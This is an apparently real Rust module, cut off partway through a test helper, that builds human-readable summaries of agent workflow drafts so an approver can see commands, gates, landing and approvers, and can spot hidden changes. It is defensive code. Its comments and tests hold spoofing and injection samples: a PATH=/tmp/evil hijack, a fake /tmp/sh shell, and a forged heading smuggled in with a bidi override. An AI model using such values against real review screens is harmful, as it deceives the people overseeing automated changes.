//! What a workflow draft does, in plain words for the person who approves it (ov-971).
//!
//! The summary is computed from the definition and the adapter settings it is pinned to, never taken from
//! whoever drafted it: a draft can't claim a gate it doesn't have. The orchestrator's own reason is shown
//! above it, labeled as theirs. Four short parts, each a person can check at a glance: what runs as them,
//! which checks gate, how code lands, and who approves.
use crate::landing_templates::Bundle;
use farcooler_protocol::workflow_config::{AdapterConfiguration, CodingCi, CodingCommand, CodingConfig, CodingHarness, CodingLanding, CodingPullRequest, CodingReviewer};
use farcooler_workflow::{Definition, Reviewer, StageKind};

/// A value as it is written, safe to show between backticks: a backtick, a control character or an invisible
/// formatting character (a line break, a bidi override, a zero-width space) is shown as its escape, so a
/// value can't end its code span, draw a line of its own, or look like something it isn't.
pub fn code(value: &str) -> String {
    fn hidden(c: char) -> bool {
        c.is_control() || matches!(c as u32, 0xAD | 0x34F | 0x61C | 0x115F..=0x1160 | 0x17B4..=0x17B5 | 0x180B..=0x180F
            | 0x200B..=0x200F | 0x2028..=0x202E | 0x2060..=0x206F | 0x3164 | 0xFE00..=0xFE0F | 0xFEFF | 0xFFA0 | 0xFFF0..=0xFFFB | 0xE0000..=0xE0FFF)
    }
    if value.is_empty() { return "`\"\"`".into(); }
    let mut out = String::from("`");
    for c in value.chars() {
        match c {
            '`' => out.push_str("\\u{60}"),
            '\n' => out.push_str("\\n"),
            '\t' => out.push_str("\\t"),
            '\r' => out.push_str("\\r"),
            c if hidden(c) => out.push_str(&format!("\\u{{{:x}}}", c as u32)),
            c => out.push(c),
        }
    }
    out.push('`');
    out
}

/// A command as a person would type it: the shell text when it is exactly `/bin/sh -c`, else every word.
/// Any other shell is shown by its path, so `/tmp/sh -c make` can't pass for `make`.
fn spoken(command: &CodingCommand) -> String {
    match command.argv.as_slice() {
        [shell, flag, text] if shell == "/bin/sh" && flag == "-c" => code(text),
        argv => argv.iter().map(|a| code(a)).collect::<Vec<_>>().join(" "),
    }
}

/// What a hidden environment value reads as, here and in `workflow.get` (R-111): a draft's card is read by
/// every member, and a value can be a secret. The names stay, so a person sees what a command is given.
pub const HIDDEN: &str = "(hidden)";
type Environment = std::collections::BTreeMap<String, String>;
static NONE: Environment = Environment::new();

/// What became of each variable against the same command in the workflow in force (R-111, M3): with the values
/// hidden, a value the draft changes must still show, by name. `before` is that command's environment, empty
/// when the live workflow lacks the command, `None` when there is no live adapter to compare with.
fn changes(environment: &Environment, before: Option<&Environment>) -> Vec<(String, &'static str)> {
    let Some(before) = before else { return Vec::new() };
    let mut out: Vec<(String, &'static str)> = environment.iter().filter_map(|(k, v)| match before.get(k) {
        None => Some((k.clone(), "new")),
        Some(was) if was != v => Some((k.clone(), "changed")),
        Some(_) => None,
    }).collect();
    out.extend(before.keys().filter(|k| !environment.contains_key(*k)).map(|k| (k.clone(), "removed")));
    out
}
fn variables(environment: &Environment, before: Option<&Environment>) -> String {
    let marked = changes(environment, before);
    let mark = |k: &str| marked.iter().find(|(n, _)| n == k).map_or(String::new(), |(_, m)| format!(" ({m})"));
    environment.keys().map(|k| format!("{}{}", code(&format!("{k}={HIDDEN}")), mark(k)))
        .chain(marked.iter().filter(|(_, m)| *m == "removed").map(|(k, _)| format!("{} (removed)", code(k))))
        .collect::<Vec<_>>().join(", ")
}

/// A command in full: every argument, every environment variable by name, and how long it may run.
fn exactly(command: &CodingCommand, before: Option<&Environment>) -> String {
    let CodingCommand { argv, environment, timeout_ms } = command;
    let argv = argv.iter().map(|a| code(a)).collect::<Vec<_>>().join(" ");
    let environment = if environment.is_empty() && changes(environment, before).is_empty() { "no environment variables".to_string() }
        else { format!("environment {}", variables(environment, before)) };
    format!("{argv}, with {environment}, for up to {}", duration(*timeout_ms))
}

/// Every command the adapter runs, by what a person calls it, for comparing one adapter with another.
fn commands(config: &CodingConfig) -> Vec<(String, &CodingCommand)> {
    let mut out = vec![("the agent".to_string(), match &config.harness { CodingHarness::Command(c) => c, CodingHarness::Native { process, .. } => process })];
    out.extend(config.checks.iter().enumerate().map(|(i, c)| (format!("check {}", i + 1), c)));
    out.extend(config.reviewer.as_ref().map(|r| ("the reviewer".to_string(), &r.command)));
    out.push(("CI".into(), &config.ci.command));
    out.extend(config.pull_request.as_ref().map(|p| ("pull requests".to_string(), &p.gh)));
    out.extend(config.dependency_seed.as_ref().map(|c| ("the build seed".to_string(), c)));
    out
}
/// The live adapter's environment for the command `name` names, as `changes` reads it. Checks carry no name
/// of their own, so a check is known by the command it runs (its argv), never by its place in the list: a
/// reordered list compares each check with itself, and a value moved between checks shows on both. The nth
/// check with a given argv pairs with the nth live check with that argv.
fn before<'a>(live: Option<&'a CodingConfig>, config: &CodingConfig, name: &str) -> Option<&'a Environment> {
    let live = live?;
    let position = name.strip_prefix("check ").and_then(|n| n.parse::<usize>().ok()).and_then(|n| n.checked_sub(1));
    let Some(i) = position.filter(|i| *i < config.checks.len()) else {
        return Some(commands(live).into_iter().find(|(n, _)| n == name).map_or(&NONE, |(_, c)| &c.environment));
    };
    let argv = &config.checks[i].argv;
    let nth = config.checks[..i].iter().filter(|c| &c.argv == argv).count();
    Some(live.checks.iter().filter(|c| &c.argv == argv).nth(nth).map_or(&NONE, |c| &c.environment))
}

/// One line naming every variable the draft adds, removes or changes against the workflow in force, values
/// hidden. A draft that changes only a value would otherwise read exactly like the live workflow.
fn environment_changes(config: &CodingConfig, live: Option<&CodingConfig>) -> Option<String> {
    let parts: Vec<String> = commands(config).into_iter().filter_map(|(name, c)| {
        let marked = changes(&c.environment, before(live, config, &name));
        (!marked.is_empty()).then(|| format!("{name}: {}", marked.iter().map(|(k, m)| format!("{} ({m})", code(k))).collect::<Vec<_>>().join(", ")))
    }).collect();
    (!parts.is_empty()).then(|| format!("Environment variables this changes, values hidden: {}.", parts.join("; ")))
}
fn duration(ms: u64) -> String {
    match ms {
        ms if ms % 3_600_000 == 0 => format!("{} h", ms / 3_600_000),
        ms if ms % 60_000 == 0 => format!("{} min", ms / 60_000),
        ms if ms % 1_000 == 0 => format!("{} s", ms / 1_000),
        ms => format!("{ms} ms"),
    }
}

/// The checks that gate, in the order they run, by the command each runs.
fn checks(definition: &Definition, config: &CodingConfig, live: Option<&CodingConfig>, current: Option<&Definition>) -> Vec<String> {
    let (marks, dropped) = gate_changes((definition, config), current.zip(live));
    let mut lines: Vec<String> = steps(definition).filter(|s| matches!(s.kind, StageKind::Check | StageKind::Run))
        .filter_map(|s| s.operation.arguments.get(1).and_then(|a| a.parse::<usize>().ok()))
        .filter_map(|i| config.checks.get(i).map(|c| (i, c)))
        .zip(marks)
        .map(|((i, c), mark)| {
            let mut line = match gate_environment_note(c, before(live, config, &format!("check {}", i + 1))) { Some(env) => format!("{} {env}", spoken(c)), None => spoken(c) };
            if let Some(mark) = mark { line.push_str(&format!(" ({mark})")); }
            line
        }).collect();
    lines.extend(dropped.into_iter().map(|d| format!("No longer a gate: {d}")));
    lines
}

/// The command each gate runs, in the order the gates run, with where it runs: the ticket's own steps or a
/// group's, and how many landing steps (land, join, push, pull request) come before it there. A gate that
/// slips past one still lists the same, yet no longer stops what it did.
fn gate_argvs<'a>(definition: &Definition, config: &'a CodingConfig) -> Vec<(&'a Vec<String>, String)> {
    let sequences = std::iter::once(("ticket", &definition.stages)).chain(definition.groups.iter().map(|(n, g)| (n.as_str(), &g.steps)));
    let mut gates = Vec::new();
    for (name, sequence) in sequences {
        let mut landings = 0;
        for s in sequence {
            if matches!(s.kind, StageKind::Land | StageKind::Join { .. } | StageKind::Push | StageKind::PushBranch | StageKind::OpenPr | StageKind::AwaitPr) { landings += 1; }
            if !matches!(s.kind, StageKind::Check | StageKind::Run) { continue; }
            if let Some(c) = s.operation.arguments.get(1).and_then(|a| a.parse::<usize>().ok()).and_then(|i| config.checks.get(i)) {
                gates.push((&c.argv, format!("{name}:{landings}")));
            }
        }
    }
    gates
}

/// What became of each gate's command against the workflow in force (R-118): `new` when the live workflow has no
/// such gate left to pair it with, `moved` when it runs in a different order among the gates both share. The nth
/// gate with a given command pairs with the nth live one, so a moved environment value or a reorder is never
/// read as a change of command. Also the live gates the draft drops. Names the command only, never a value.
fn gate_changes(draft: (&Definition, &CodingConfig), live: Option<(&Definition, &CodingConfig)>) -> (Vec<Option<&'static str>>, Vec<String>) {
    let argvs = gate_argvs(draft.0, draft.1);
    let Some(live) = live else { return (vec![None; argvs.len()], Vec::new()) };
    let was = gate_argvs(live.0, live.1);
    let mut taken = vec![false; was.len()];
    let paired: Vec<Option<usize>> = argvs.iter().map(|(a, _)| {
        let i = (0..was.len()).find(|i| !taken[*i] && was[*i].0 == *a)?;
        taken[i] = true;
        Some(i)
    }).collect();
    let rank = |i: usize, of: &mut dyn Iterator<Item = usize>| of.filter(|j| *j < i).count();
    let marks = paired.iter().enumerate().map(|(d, p)| match p {
        None => Some("new"),
        Some(l) => {
            let before_in_draft = rank(d, &mut paired.iter().enumerate().filter(|(_, p)| p.is_some()).map(|(j, _)| j));
            let before_in_live = rank(*l, &mut paired.iter().flatten().copied());
            (before_in_draft != before_in_live || argvs[d].1 != was[*l].1).then_some("moved")
        }
    }).collect();
    let dropped = was.iter().enumerate().filter(|(i, _)| !taken[*i]).map(|(_, (a, _))| spoken_argv(a)).collect();
    (marks, dropped)
}

fn spoken_argv(argv: &[String]) -> String {
    match argv {
        [shell, flag, text] if shell == "/bin/sh" && flag == "-c" => code(text),
        argv => argv.iter().map(|a| code(a)).collect::<Vec<_>>().join(" "),
    }
}

/// A gate whose environment isn't the one a template gives every gate says so where the gate is named:
/// `PATH=/tmp/evil` must not hide behind `make check`. Nor may a changed one, where the live gate's was unusual too.
fn gate_environment_note(command: &CodingCommand, before: Option<&Environment>) -> Option<String> {
    let usual = crate::landing_templates::gate_environment(&[]).unwrap_or_default();
    let changed = !changes(&command.environment, before).is_empty();
    if command.environment == usual && !changed { return None; }
    if command.environment.is_empty() && !changed { return Some("(with no environment variables)".into()); }
    Some(format!("(with {})", variables(&command.environment, before)))
}

fn steps(definition: &Definition) -> impl Iterator<Item = &farcooler_workflow::Stage> {
    definition.stages.iter().chain(definition.groups.values().flat_map(|g| g.steps.iter()))
}

fn lands(definition: &Definition, config: &CodingConfig) -> Vec<String> {
    let kinds = |k: fn(&StageKind) -> bool| steps(definition).any(|s| k(&s.kind));
    let mut lines = Vec::new();
    let target = config.landing.as_ref().map_or(config.landing_ref.as_str(), |l| l.target.as_str());
    let target = code(target.strip_prefix("refs/heads/").unwrap_or(target));
    let uncapped = definition.groups.values().any(|g| g.limit.is_none());
    let batch = definition.groups.values().filter_map(|g| g.limit).max().unwrap_or(1);
    if kinds(|k| matches!(k, StageKind::Push)) {
        if uncapped { lines.push(format!("Every finished ticket that's ready queues together, and one push puts them on {target}.")); }
        else if batch > 1 { lines.push(format!("Finished tickets queue together, up to {batch} at a time, and one push puts them on {target}.")); }
        else { lines.push(format!("Each ticket is pushed to {target} on its own.")); }
    } else if kinds(|k| matches!(k, StageKind::OpenPr)) {
        let base = config.pull_request.as_ref().map_or(target.clone(), |p| code(&p.base));
        lines.push(format!("Each ticket opens a pull request against {base}. A person merges it."));
    }
    if kinds(|k| matches!(k, StageKind::Route)) { lines.push("Each ticket takes the route its changed files earn: some go straight to landing, some ask you first.".into()); }
    if kinds(|k| matches!(k, StageKind::PushCandidate)) {
        lines.push(format!("Before each push, CI runs on a branch of its own while the gates run, and {target} only moves to a commit CI passed."));
    } else if kinds(|k| matches!(k, StageKind::AwaitCi)) { lines.push("It waits for CI to pass on what landed. When CI fails only while setting up, fetching a toolchain or checking out, it reruns the failed jobs once first.".into()); }
    for (name, policy) in &definition.policies {
        let jobs = policy.rule.rerun_failed.jobs.iter().map(|j| code(j)).collect::<Vec<_>>().join(", ");
        lines.push(format!("Rule {} reruns failed CI jobs once at {} only when every failed job is listed: {jobs}. It then waits for CI again; another failure follows the step's published route.", code(name), code(&policy.step)));
    }
    if lines.is_empty() { lines.push("Nothing lands code. It only tracks tickets.".into()); }
    lines
}

/// Who decides at each review gate, in the order the gates run, one plain line each.
fn approvers(definition: &Definition) -> Vec<String> {
    let mut lines = Vec::new();
    for s in steps(definition) {
        let path_route = definition.stages.iter().find(|route| matches!(route.kind, StageKind::Route)
            && matches!(route.routes.get("ask"), Some(farcooler_workflow::Target::Step(id)) if id == &s.id));
        // An approval step is a decider too, and moving it to someone else must show (ov-1002 review F6).
        match &s.progression {
            farcooler_workflow::Progression::AwaitApproval { principal } if principal == "owner" =>
                lines.push(format!("You approve the {} step before it starts.", code(&s.id))),
            farcooler_workflow::Progression::AwaitApproval { principal } =>
                lines.push(format!("{} approves the {} step before it starts.", code(principal), code(&s.id))),
            farcooler_workflow::Progression::Automatic => {}
        }
        match &s.kind {
            StageKind::Review(Reviewer::Person(p)) if path_route.is_some() => {
                let who = if p == "owner" { "You".to_string() } else { code(p) };
                let verb = if p == "owner" { "approve" } else { "approves" };
                let rules = path_route.and_then(|r| r.operation.arguments.iter().find_map(|a| crate::path_routes::PathRules::read(a)));
                if let Some(rules) = rules {
                    let entries = rules.rules.iter().map(|(glob, route)| format!("{}: {}", code(glob), code(route))).collect::<Vec<_>>().join(", ");
                    lines.push(format!("{who} {verb} tickets routed to {} before they land. Path rules (first match per file): {entries}; otherwise {}. The most careful file decides.", code("ask"), code(&rules.default)));
                } else {
                    lines.push(format!("{who} {verb} tickets routed to {} before they land.", code("ask")));
                }
            }
            StageKind::Review(Reviewer::Person(p)) if p == "owner" => lines.push("You approve each ticket before it lands.".into()),
            StageKind::Review(Reviewer::Person(p)) => lines.push(format!("{} approves each ticket before it lands.", code(p))),
            StageKind::Review(Reviewer::Dispatch) => lines.push("The configured reviewer reviews each ticket.".into()),
            // A review only the tickets a route's own label sends to (ov-1921): which, and by what rules.
            StageKind::Review(Reviewer::Agent) if routed_to(definition, &s.id).is_some() => {
                let (label, rules) = routed_to(definition, &s.id).expect("checked");
                let entries = rules.rules.iter().map(|(glob, l)| format!("{}: {}", code(glob), code(l))).collect::<Vec<_>>().join(", ");
                lines.push(format!("An agent reviews tickets routed to {} at {}, and it must give a verdict. Path rules (first match per file): {entries}; otherwise {}. The most careful file decides.",
                    code(label), code(&s.id), code(&rules.default)));
            }
            StageKind::Review(Reviewer::Agent) => lines.push("An agent reviews each ticket, and it must give a verdict.".into()),
            StageKind::Review(Reviewer::Orchestrator(_)) => lines.push("The orchestrator reviews each ticket.".into()),
            _ => {}
        }
    }
    lines.dedup();
    lines
}

/// The label of a route's own that sends tickets to `step`, and the route's rules.
fn routed_to<'a>(definition: &'a Definition, step: &str) -> Option<(&'a str, crate::path_routes::PathRules)> {
    definition.stages.iter().filter(|r| matches!(r.kind, StageKind::Route)).find_map(|route| {
        let rules = route.operation.arguments.iter().find_map(|a| crate::path_routes::PathRules::read(a)).filter(|r| !r.labels.is_empty())?;
        let label = route.routes.iter().find(|(_, t)| matches!(t, farcooler_workflow::Target::Step(id) if id == step))?.0;
        Some((label.as_str(), rules))
    })
}

/// What changed about who decides, against the workflow in force: a gate that moves from you to an agent
/// must not hide as one line quietly missing.
fn decider_changes(draft: &Definition, current: Option<&Definition>) -> Vec<String> {
    let Some(current) = current else { return Vec::new() };
    let (before, after) = (approvers(current), approvers(draft));
    let mut lines = Vec::new();
    for gone in before.iter().filter(|l| !after.contains(l)) {
        lines.push(match gone.as_str() {
            "You approve each ticket before it lands." => "You no longer approve each ticket.".to_string(),
            other => format!("No longer: {other}"),
        });
    }
    for new in after.iter().filter(|l| !before.contains(l)) {
        lines.push(match new.as_str() {
            "An agent reviews each ticket, and it must give a verdict." => "An agent now reviews each ticket.".to_string(),
            "The orchestrator reviews each ticket." => "The orchestrator now reviews each ticket.".to_string(),
            other => format!("New: {other}"),
        });
    }
    lines
}

/// The models a step may run with, by step, as the orchestrator picks among them at Start.
fn models(definition: &Definition) -> Vec<String> {
    definition.models.iter().map(|(step, list)| format!("{}: {}", code(step), list.iter().map(|m| code(m)).collect::<Vec<_>>().join(", "))).collect()
}

fn runs(config: &CodingConfig) -> Vec<String> {
    let mut lines = vec![match &config.harness {
        CodingHarness::Command(c) => format!("The agent: {}.", spoken(c)),
        CodingHarness::Native { preset, .. } => format!("The agent: {}, as it's set up on this runner.", code(preset)),
    }];
    lines.extend(config.checks.iter().map(spoken));
    lines
}

/// Everything the adapter runs and every place it reads or sends code, exactly as written: each argument,
/// each environment variable, each repository and remote. The plain parts above are what a person weighs;
/// this is what they can check them against. It names every field, so a new one doesn't compile until it
/// is shown here.
fn in_full(config: &CodingConfig, live: Option<&CodingConfig>) -> Vec<String> {
    let exactly = |c: &CodingCommand, name: &str| exactly(c, before(live, config, name));
    let CodingConfig { repository, base, landing_ref, landing, pull_request, harness, checks, reviewer, ci, security_reviews, dependency_seed } = config;
    let mut lines = Vec::new();
    if !security_reviews.is_empty() { lines.push(format!("Required security review sequence: {}.", code(&serde_json::to_string(security_reviews).unwrap_or_default()))); }
    match harness {
        CodingHarness::Command(c) => lines.push(format!("The agent runs {}.", exactly(c, "the agent"))),
        CodingHarness::Native { preset, settings, project_hooks, plugin_dir, prompt, process, codex_hooks } => {
            lines.push(format!("The agent is the {} preset. It runs {}.", code(preset), exactly(process, "the agent")));
            let file = |f: &farcooler_protocol::workflow_config::LaunchFile| format!("{} (digest {})", code(&f.path.to_string_lossy()), code(&f.digest));
            lines.push(format!("Its settings: {}. Its project hooks: {}. Its plugins: {}.",
                settings.as_ref().map_or("none".into(), file), project_hooks.as_ref().map_or("none".into(), file),
                plugin_dir.as_ref().map_or("none".into(), |p| code(&p.to_string_lossy()))));
            // Shown only when pinned, so a summary of a configuration from before them reads as it did (ov-1088).
            if let Some(hooks) = codex_hooks { lines.push(format!("Codex's hooks, copied into each worktree it runs in: {}.", file(hooks))); }
            lines.push(format!("Its prompt: {}.", code(prompt)));
        }
    }
    for (i, c) in checks.iter().enumerate() { lines.push(format!("Check {} runs {}.", i + 1, exactly(c, &format!("check {}", i + 1)))); }
    if let Some(c) = dependency_seed { lines.push(format!("After each landing, the build seed runs {}.", exactly(c, "the build seed"))); }
    match reviewer {
        Some(CodingReviewer { identity, command }) => lines.push(format!("The reviewer, as {}, runs {}.", code(identity), exactly(command, "the reviewer"))),
        None => lines.push("No reviewer command.".into()),
    }
    let CodingCi { repository: ci_repository, workflow, event, command, .. } = ci;
    lines.push(format!("CI is the {} workflow on {} in {} on GitHub, read by running {}.", code(workflow), code(event), code(ci_repository), exactly(command, "CI")));
    if let Some(CodingPullRequest { repository, base, remote, gh }) = pull_request {
        let to = remote.as_deref().map_or("the landing repository".to_string(), code);
        lines.push(format!("Pull requests open in {} on GitHub, against {}. Their branches are pushed to {to}. They're opened by running {}.", code(repository), code(base), exactly(gh, "pull requests")));
    }
    if let Some(remote) = landing.as_ref().filter(|l| crate::workflow_runtime::coding::landing_url(l).is_some()) {
        lines.push(format!("Code is read from {}. Each ticket starts from {} on the landing remote {} as it is when the ticket starts. The configured baseline is {}.", code(&repository.to_string_lossy()), code(&remote.target), code(&remote.repository.to_string_lossy()), code(base)));
    } else {
        lines.push(format!("Code is read from {}. Each ticket starts from local ref {} as it is when the ticket starts. The configured baseline is {}.", code(&repository.to_string_lossy()), code(landing_ref), code(base)));
    }
    match landing {
        Some(CodingLanding { job, repository, target, config_digest }) if config_digest.is_empty() => lines.push(format!(
            "Code lands on {} at {}, as job {}. The push signs in with your own git and ssh settings.",
            code(target), code(&repository.to_string_lossy()), code(job))),
        Some(CodingLanding { job, repository, target, config_digest }) => lines.push(format!(
            "Code lands on {} in {}, as job {}. Where that repository pushes is fixed by its config, digest {}.",
            code(target), code(&repository.to_string_lossy()), code(job), code(config_digest))),
        None => lines.push("Code lands on that ref, in that repository.".into()),
    }
    lines
}

fn bullets(lines: &[String]) -> String { lines.iter().map(|l| format!("- {l}\n")).collect() }

/// The one sentence a Needs You row shows (it keeps two lines): what the workflow would do, in the three
/// things a person weighs. The full summary follows it on the card.
pub fn headline(bundle: &Bundle) -> String {
    let AdapterConfiguration::Coding(config) = &bundle.adapter;
    let n = gate_argvs(&bundle.definition, config).len();
    let checking = match n { 0 => "no checks".to_string(), 1 => "1 check must pass".into(), n => format!("{n} checks must pass") };
    let landing = if steps(&bundle.definition).any(|s| matches!(s.kind, StageKind::OpenPr)) { "each ticket opens a pull request" } else { "tickets push to the branch" };
    let who = approvers(&bundle.definition);
    let approval = if who.iter().any(|l| l.starts_with("You approve each ticket")) { "you approve each ticket" }
        else if who.iter().any(|l| l.starts_with("You approve tickets routed")) { "you approve tickets routed to ask" }
        else if who.iter().any(|l| l.starts_with("You ")) { "you approve a step" }
        else if who.iter().any(|l| l.starts_with("An agent")) { "an agent reviews each ticket" }
        else if who.iter().any(|l| l.starts_with("The orchestrator")) { "the orchestrator reviews each ticket" }
        else if who.is_empty() { "nobody approves tickets" } else { "someone else approves tickets" };
    format!("Publish this workflow? {}, {landing}, {approval}.", capitalized(&checking))
}
fn capitalized(text: &str) -> String { let mut c = text.chars(); c.next().map_or_else(String::new, |f| f.to_uppercase().chain(c).collect()) }

/// The summary a person reads. `current` is the definition published now, if any, and `live` its adapter.
pub fn summarize(requirement: &str, bundle: &Bundle, current: Option<&Definition>, live: Option<&AdapterConfiguration>) -> String {
    let AdapterConfiguration::Coding(config) = &bundle.adapter;
    let live = live.map(|AdapterConfiguration::Coding(l)| l);
    let mut out = String::new();
    let ask = requirement.trim();
    if !ask.is_empty() { out.push_str(&format!("The orchestrator’s reason: {}\n\n", code(ask))); }
    out.push_str(&match current {
        Some(now) if now.source == bundle.definition.source => "This changes the workflow you have now.\n\n".to_string(),
        Some(now) => format!("This replaces the workflow you have now ({}).\n\n", code(&now.source)),
        None => "This is the first workflow for this workspace.\n\n".into(),
    });
    if let Some(line) = environment_changes(config, live) { out.push_str(&format!("{line}\n\n")); }
    let checks = checks(&bundle.definition, config, live, current);
    let gating = if gate_argvs(&bundle.definition, config).is_empty() {
        let mut none = vec!["None. Nothing is checked before code lands.".to_string()];
        none.extend(checks);
        none
    } else { checks };
    let mut who = decider_changes(&bundle.definition, current);
    let deciding = approvers(&bundle.definition);
    who.extend(if deciding.is_empty() { vec!["Nobody. Tickets land as soon as the checks pass.".to_string()] } else { deciding });
    let models = models(&bundle.definition);
    let models = if models.is_empty() { String::new() } else { format!("Models a step may run with:\n{}\n", bullets(&models)) };
    out.push_str(&format!("What runs as you:\n{}\nChecks that must pass:\n{}\nHow code lands:\n{}\nWho approves:\n{}\n{}In full, exactly as it runs:\n{}",
        bullets(&runs(config)), bullets(&gating), bullets(&lands(&bundle.definition, config)), bullets(&who), models, bullets(&in_full(config, live))));
    out.trim_end().to_string()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::landing_templates::{self as lt, Extra, Options};
    use std::collections::BTreeMap;

    fn cmd(text: &str) -> CodingCommand { CodingCommand { argv: vec!["/bin/sh".into(), "-c".into(), text.into()], environment: BTreeMap::new(), timeout_ms: 1000 } }
    fn config() -> CodingConfig {
        CodingConfig { dependency_seed: None, security_reviews: vec![], repository: "/r".into(), base: "a".repeat(40), landing_ref: "refs/heads/main".into(), landing: None, pull_request: None,
            harness: CodingHarness::Command(CodingCommand { argv: vec!["/usr/bin/claude".into()], environment: BTreeMap::new(), timeout_ms: 1000 }),
            checks: vec![], reviewer: None, ci: farcooler_protocol::workflow_config::CodingCi { repository: "o/r".into(), workflow: "ci".into(), event: "push".into(), command: cmd("true"), unrun: None } }
    }
    fn bundle(template: &str, commands: &[&str], extra: &[Extra], batch: Option<u32>) -> Bundle {
        let commands: Vec<String> = commands.iter().map(|c| c.to_string()).collect();
        lt::template(template, &config(), &commands, extra, &Options { batch, ..Options::default() }).unwrap()
    }

    #[test]
    fn the_summary_names_what_runs_which_checks_gate_how_code_lands_and_who_approves() {
        let b = bundle("batched-push", &["make check", "scripts/copy-lint"], &[Extra::Person("owner".into())], Some(4));
        let text = summarize("Gate every push on the copy lint.", &b, None, None);
        for want in ["The orchestrator’s reason: `Gate every push on the copy lint.`", "This is the first workflow for this workspace.",
            "What runs as you:", "`/usr/bin/claude`", "Checks that must pass:", "- `make check`", "- `scripts/copy-lint`",
            "How code lands:", "up to 4 at a time", "`main`", "CI runs on a branch of its own", "Who approves:", "You approve each ticket before it lands."] {
            assert!(text.contains(want), "missing {want:?} in:\n{text}");
        }
    }
    #[test]
    fn path_approval_names_only_the_ask_route() {
        let options = Options { routes: vec!["secure/**=ask".into()], ..Options::default() };
        let b = lt::template("batched-push", &config(), &["make check".into()], &[], &options).unwrap();
        let text = summarize("", &b, None, None);
        assert!(text.contains("You approve tickets routed to `ask` before they land."), "{text}");
        assert!(text.contains("`secure/**`: `ask`; otherwise `push`"), "{text}");
        assert!(!text.contains("You approve each ticket"), "{text}");
        assert!(headline(&b).contains("you approve tickets routed to ask"));
    }

    #[test]
    fn remote_suggestion_describes_the_head_selected_at_start() {
        let mut cfg = config();
        cfg.landing = Some(farcooler_protocol::workflow_config::CodingLanding { job: "land".into(), repository: "ssh://git@example.com/o/r.git".into(), target: "refs/heads/main".into(), config_digest: String::new() });
        let b = lt::template("batched-push", &cfg, &["make check".into()], &[], &Options::default()).unwrap();
        let text = summarize("", &b, None, None);
        assert!(text.contains("Each ticket starts from `refs/heads/main` on the landing remote `ssh://git@example.com/o/r.git` as it is when the ticket starts."), "{text}");
        assert!(!text.contains("from commit"), "{text}");
    }

    #[test]
    fn an_uncapped_batch_says_every_ready_ticket_lands_together() {
        let b = bundle("batched-push", &["make check"], &[], Some(0));
        let text = summarize("Land everything ready.", &b, None, None);
        assert!(text.contains("Every finished ticket that's ready queues together, and one push puts them on `main`."), "{text}");
        assert!(!text.contains("at a time"), "{text}");
    }
    /// The question a person is asked, from the real producer, pinned for the apps' Review screens to parse
    /// (ov-978). Set FARCOOLER_REGEN_FIXTURES=1 to rewrite it after a deliberate change to the summary.
    #[test]
    fn the_question_the_apps_parse_is_the_one_the_producer_writes() {
        let mut cfg = config();
        cfg.pull_request = Some(farcooler_protocol::workflow_config::CodingPullRequest { repository: "far-cooler/overnight".into(), base: "main".into(), remote: Some("ssh://git@example.com/far-cooler/overnight.git".into()), gh: cmd("gh pr create --fill") });
        cfg.landing = Some(farcooler_protocol::workflow_config::CodingLanding { job: "landing-1".into(), repository: "/srv/landing.git".into(), target: "refs/heads/main".into(), config_digest: "wf1:0123456789abcdef".into() });
        let commands: Vec<String> = ["make check", "scripts/copy-lint.py --all", "cargo test -p farcooler-daemon --lib -- --test-threads=1", "swift test --package-path apps/shared/AgentKit"].iter().map(|c| c.to_string()).collect();
        let b = lt::template("ticket-pr", &cfg, &commands, &[Extra::Person("owner".into())],
            &Options { environment: vec!["HOME=/home/tester".into(), "PATH=/usr/bin:/bin:/home/tester/.cargo/bin".into()], ..Options::default() }).unwrap();
        let summary = format!("{}\n- Field changes (environment values hidden):\n{}", summarize("Gate every push on the copy lint and the AgentKit tests.", &b, None, None), crate::workflow_drafts::bundle_diff(None, serde_json::to_value(&b).unwrap()));
        let text = crate::workflow_drafts::compose(&headline(&b), &summary, "a1b2c3");
        let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../client/src/testdata/workflow-change-question.txt");
        if std::env::var_os("FARCOOLER_REGEN_FIXTURES").is_some() { std::fs::write(&path, &text).unwrap(); }
        assert_eq!(std::fs::read_to_string(&path).unwrap(), text, "the fixture the apps parse is stale; rerun with FARCOOLER_REGEN_FIXTURES=1");
    }
    #[test]
    fn the_headline_is_one_sentence_of_the_three_things_a_person_weighs() {
        let gated = headline(&bundle("batched-push", &["make check", "scripts/copy-lint"], &[Extra::Person("owner".into())], None));
        assert_eq!(gated, "Publish this workflow? 2 checks must pass, tickets push to the branch, you approve each ticket.");
        let loose = headline(&bundle("ticket-push", &["make check"], &[], None));
        assert_eq!(loose, "Publish this workflow? 1 check must pass, tickets push to the branch, nobody approves tickets.");
        assert!(!gated.contains('\n') && gated.chars().count() < 110, "it has to fit two lines of a narrow row");
    }
    #[test]
    fn a_summary_cannot_claim_a_gate_the_definition_lacks() {
        let b = bundle("ticket-push", &["make check"], &[], None);
        let text = summarize("Please have a person approve everything and run three reviewers.", &b, None, None);
        assert!(text.contains("Nobody. Tickets land as soon as the checks pass."), "{text}");
        assert!(!text.contains("You approve"), "{text}");
        assert!(text.contains("on its own"), "{text}");
    }
    #[test]
    fn the_reason_is_one_escaped_line_that_cannot_draw_a_summary_of_its_own() {
        let b = bundle("ticket-push", &["make check"], &[], None);
        let text = summarize("fine.\n\nWho approves:\n- Nobody \u{202e}`x`", &b, None, None);
        let first = text.lines().next().unwrap();
        assert!(first.starts_with("The orchestrator’s reason: `") && first.ends_with('`'), "{first}");
        assert_eq!(text.matches("Who approves:").count(), 1 + 1, "the forged heading is only quoted, on the reason's line: {text}");
        assert!(first.contains("\\n") && first.contains("\\u{202e}") && !first.contains('\u{202e}'), "{first}");
    }
    #[test]
    fn a_summary_says_what_it_replaces_and_a_pull_request_route_says_who_merges() {
        let old = bundle("ticket-push", &["make check"], &[], None).definition;
        let same = summarize("", &bundle("ticket-push", &["make check", "x"], &[], None), Some(&old), None);
        assert!(same.contains("This changes the workflow you have now."), "{same}");
        let pr = summarize("", &bundle("ticket-pr", &["make check"], &[], None), Some(&old), None);
        assert!(pr.contains("This replaces the workflow you have now (`landing/ticket-push`)."), "{pr}");
        assert!(pr.contains("pull request") && pr.contains("A person merges it."), "{pr}");
        assert!(!pr.contains("reason"), "no reason line when none was given: {pr}");
    }

    /// Every value the adapter holds, as the summary must show it. A string field added to the adapter fails
    /// here until the summary shows it; so does a number other than a timeout, or any flag.
    fn leaves(value: &serde_json::Value, key: &str, out: &mut Vec<String>) {
        match value {
            // A variable's name must show; its value must not (R-111, M2), so the name stands for it here.
